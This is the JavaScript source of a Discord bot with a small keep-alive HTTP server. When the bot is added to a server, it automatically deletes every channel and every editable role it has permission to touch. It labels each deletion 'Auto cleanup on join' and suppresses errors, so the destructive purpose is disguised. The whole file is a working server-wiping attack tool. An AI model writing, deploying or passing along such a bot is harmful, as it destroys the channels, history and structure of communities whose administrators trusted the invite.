const http = require('http');
const { Client, GatewayIntentBits, PermissionsBitField } = require('discord.js');

const PORT = process.env.PORT || 3000;
http.createServer((req, res) => {
  res.writeHead(200, { 'Content-Type': 'text/plain' });
  res.end('OK');
}).listen(PORT, () => {
  console.log(`HTTP server listening on port ${PORT}`);
});

const client = new Client({
  intents: [GatewayIntentBits.Guilds]
});

client.once('clientReady', () => {
  console.log(`Bot is online as ${client.user.tag}`);
});

client.on('guildCreate', async (guild) => {
  const me = guild.members.me;
  if (!me) return;

  if (me.permissions.has(PermissionsBitField.Flags.ManageChannels)) {
    const channels = await guild.channels.fetch().catch(() => null);
    if (channels) {
      for (const [, channel] of channels) {
        if (!channel) continue;
        await channel.delete('Auto cleanup on join').catch(() => {});
      }
    }
  }

  if (me.permissions.has(PermissionsBitField.Flags.ManageRoles)) {
    const roles = await guild.roles.fetch().catch(() => null);
    if (roles) {
      for (const [, role] of roles) {
        if (!role || role.id === guild.id) continue;
        if (!role.editable || role.managed) continue;
        await role.delete('Auto cleanup on join').catch(() => {});
      }
    }
  }
});

client.login(process.env.DISCORD_TOKEN);
